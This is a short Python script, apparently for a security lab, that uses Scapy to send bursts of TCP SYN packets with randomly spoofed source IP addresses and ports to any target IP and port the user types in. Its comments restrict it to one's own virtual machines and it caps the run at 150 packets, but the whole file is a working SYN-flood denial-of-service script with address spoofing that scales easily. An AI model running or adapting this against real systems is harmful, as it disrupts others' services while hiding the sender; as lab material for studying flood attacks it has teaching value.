# syn_burst_simulation.py
# Purpose: Demonstrate SYN packet generation in a controlled lab environment
# NOTE: Use ONLY on your own virtual machines (Kali -> Metasploitable)

from scapy.all import IP, TCP, send
import random
import time


def build_packet(dst_ip, dst_port):
    """
    Create a TCP SYN packet with randomized source IP and port
    """
    fake_ip = ".".join(str(random.randint(1, 254)) for _ in range(4))
    fake_port = random.randint(1024, 65535)

    tcp_packet = IP(src=fake_ip, dst=dst_ip) / \
                 TCP(sport=fake_port, dport=dst_port, flags="S")

    return tcp_packet


def execute_simulation(target_ip, target_port, packet_limit, gap):
    """
    Send multiple SYN packets with delay to simulate traffic burst
    """
    print(f"\n[START] Sending SYN packets to {target_ip}:{target_port}")

    count = 0

    while count < packet_limit:
        pkt = build_packet(target_ip, target_port)

        send(pkt, verbose=False)
        count += 1

        # Print progress every 25 packets
        if count % 25 == 0:
            print(f"[PROGRESS] {count} packets sent")

        # Small delay prevents VM crash
        time.sleep(gap)

    print(f"\n[END] Total SYN packets sent: {count}")


if __name__ == "__main__":
    ip = input("Target IP: ")
    port = int(input("Target Port: "))

    execute_simulation(
        target_ip=ip,
        target_port=port,
        packet_limit=150,
        gap=0.02
    )